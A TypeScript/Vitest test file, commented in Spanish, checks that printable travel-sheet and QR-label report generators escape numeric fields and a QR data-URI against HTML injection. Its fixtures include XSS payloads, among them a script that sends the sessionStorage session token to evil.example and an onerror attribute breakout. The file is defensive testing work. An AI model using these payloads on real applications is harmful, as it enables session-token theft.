// Los reportes imprimibles no deben poder inyectar HTML, ni por los campos numéricos.
//
// Los generadores de `src/reports/` escapan todo lo que es texto, pero dejaban pasar sin
// escapar los campos que el tipo declara `number`: `ticket.id`, los contadores de cada fila,
// los índices de ruta. Eso es seguro solo mientras el tipo se cumpla — y los tipos de
// TypeScript se borran en runtime. El valor llega de `/api/bootstrap` por `JSON.parse`, y
// `apiRequest` lo castea a `T` sin validar la forma, así que un campo que el backend
// empiece a serializar como string entra crudo en el documento.
//
// Importa por DÓNDE se pinta ese HTML: `openPrintWindow` lo escribe con `document.write`
// sobre `window.open('', '_blank')`, que es about:blank del MISMO origen. Un script
// inyectado ahí lee el `sessionStorage` donde vive el token de sesión.
//
// Estas pruebas mienten sobre los tipos a propósito (`as unknown as number`): es
// exactamente lo que pasa en runtime cuando el payload no coincide con el tipo declarado.

import { describe, expect, test } from 'vitest';

import { safeNumber } from '../utils/format';
import type { TravelSheetData } from './travelSheetReport';
import { buildTravelSheetHtml } from './travelSheetReport';
import { buildAssetQrLabelHtml } from './qrLabelReport';
import type { Activo } from '../types/app';

/** Carga útil que cierra la celda y abre un script. */
const PAYLOAD = '</td><script>fetch("https://evil.example?t="+sessionStorage.mesaItSession)</script>';

function datosDeViaje(overrides: Partial<TravelSheetData> = {}): TravelSheetData {
  return {
    department: 'Sistemas',
    monthLabel: 'Noviembre 2026',
    reporterName: 'Admin IT',
    authorizer: 'Mireya Sandoval',
    finance: 'Raquel Parra',
    fuelEfficiencyValue: 10,
    fuelLiters: 0.4,
    rows: [{
      ticketId: 101,
      createdAt: Date.parse('2026-11-01T10:00:00.000Z'),
      nombre: 'Admin IT',
      destinationCode: 'TJ02',
      destinationLabel: 'Tijuana 2',
      routeIndex: 2,
      kms: 4,
      fecha: '01/11/2026',
      motivo: 'Revisión de equipo',
    }],
    destinationRules: [{ code: 'TJ02', index: 2, label: 'Tijuana 2', kms: 4 }],
    suggestedTripsByCode: new Map([['TJ02', 1]]),
    totalTrips: 1,
    totalKms: 4,
    ...overrides,
  };
}

function activo(overrides: Partial<Activo> = {}): Activo {
  return {
    id: 1,
    tag: 'PC-001',
    tipo: 'PC',
    marca: 'Dell',
    modelo: 'Optiplex',
    serial: 'SN-1',
    estado: 'Operativo',
    ubicacion: 'Sistemas',
    departamento: 'IT',
    responsable: 'Admin IT',
    ...overrides,
  } as Activo;
}

describe('safeNumber', () => {
  test('deja pasar números normales', () => {
    expect(safeNumber(0)).toBe('0');
    expect(safeNumber(42)).toBe('42');
    expect(safeNumber(-7)).toBe('-7');
    expect(safeNumber(3.5)).toBe('3.5');
  });

  test('acepta un número en texto, que es como llega del JSON', () => {
    expect(safeNumber('42')).toBe('42');
    expect(safeNumber(' 42 ')).toBe('42');
  });

  test('un valor no numérico se reporta como 0, no como su texto', () => {
    // 0 es visiblemente incorrecto en el reporte y por lo tanto detectable; dejar pasar
    // el texto sería la inyección.
    for (const entrada of [PAYLOAD, '<b>x</b>', 'abc', '', null, undefined, {}, []]) {
      expect(safeNumber(entrada)).toBe('0');
    }
  });

  test('un valor no finito también cae en 0', () => {
    // Por esto no alcanza con `Number(x) || 0`: Infinity es truthy y se colaría.
    expect(safeNumber(Infinity)).toBe('0');
    expect(safeNumber(-Infinity)).toBe('0');
    expect(safeNumber(NaN)).toBe('0');
    expect(safeNumber('1e999')).toBe('0');
  });

  test('nunca devuelve un signo de menor ni de mayor', () => {
    for (const entrada of [PAYLOAD, '<img src=x onerror=alert(1)>', '1<2']) {
      const salida = safeNumber(entrada);
      expect(salida).not.toContain('<');
      expect(salida).not.toContain('>');
    }
  });
});

describe('buildTravelSheetHtml no inyecta por los campos numéricos', () => {
  test('un routeIndex que es HTML no llega al documento', () => {
    const html = buildTravelSheetHtml(datosDeViaje({
      rows: [{
        ...datosDeViaje().rows[0],
        routeIndex: PAYLOAD as unknown as number,
      }],
    }));

    expect(html).not.toContain('<script>');
    expect(html).not.toContain('evil.example');
    expect(html).not.toContain('</td><script');
  });

  test('un índice de regla de destino que es HTML no llega al documento', () => {
    const html = buildTravelSheetHtml(datosDeViaje({
      destinationRules: [{
        code: 'TJ02',
        index: PAYLOAD as unknown as number,
        label: 'Tijuana 2',
        kms: 4,
      }],
    }));

    expect(html).not.toContain('<script>');
    expect(html).not.toContain('evil.example');
  });

  test('un total de viajes que es HTML no llega al documento', () => {
    const html = buildTravelSheetHtml(datosDeViaje({
      totalTrips: PAYLOAD as unknown as number,
    }));

    expect(html).not.toContain('<script>');
    expect(html).not.toContain('evil.example');
  });

  test('un conteo sugerido que es HTML no llega al documento', () => {
    const html = buildTravelSheetHtml(datosDeViaje({
      suggestedTripsByCode: new Map([['TJ02', PAYLOAD as unknown as number]]),
    }));

    expect(html).not.toContain('<script>');
    expect(html).not.toContain('evil.example');
  });

  test('el reporte sigue saliendo bien con datos legítimos', () => {
    // La coerción no debe romper el caso normal: el formato es un documento que se imprime
    // y se firma, así que un 0 donde iba un 2 sería un defecto real.
    const html = buildTravelSheetHtml(datosDeViaje());
    expect(html).toContain('TOTAL DE VIAJES');
    expect(html).toContain('>1<');
    // El generador solo pasa a mayúsculas el nombre de la persona; la etiqueta del destino
    // sale tal cual del catálogo.
    expect(html).toContain('ADMIN IT');
    expect(html).toContain('Tijuana 2');
  });
});

describe('buildAssetQrLabelHtml no inyecta por el data-URI del QR', () => {
  test('un qrDataUrl con comillas no escapa del atributo src', () => {
    // Hoy el único llamador pasa canvas.toDataURL(), que no puede contener comillas. Pero
    // es una función exportada: su seguridad no debería depender de quién la llama.
    const html = buildAssetQrLabelHtml(
      activo(),
      '" onerror="fetch(\'https://evil.example\')" x="',
      new Set(['TJ02']),
    );

    // La aserción tiene que ser ESTRUCTURAL, no de substring: con las comillas escapadas,
    // el texto `onerror=` sigue presente dentro del valor del atributo, pero como texto
    // inerte. Lo que importa es que el navegador no lo lea como un atributo.
    const parsed = new DOMParser().parseFromString(html, 'text/html');
    const img = parsed.querySelector('img.qr');
    expect(img, 'la etiqueta debe seguir teniendo su <img> del QR').not.toBeNull();
    expect(img?.hasAttribute('onerror'), 'no debe existir un atributo onerror').toBe(false);
    expect(img?.getAttributeNames().sort()).toEqual(['alt', 'class', 'src']);
    // La carga útil quedó contenida como valor del src, no como markup.
    expect(img?.getAttribute('src')).toContain('onerror=');
    expect(html).toContain('&quot;');
  });

  test('un data-URI legítimo sigue funcionando', () => {
    const dataUri = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUg==';
    const html = buildAssetQrLabelHtml(activo(), dataUri, new Set(['TJ02']));
    expect(html).toContain(`src="${dataUri}"`);
    expect(html).toContain('PC-001');
  });
});
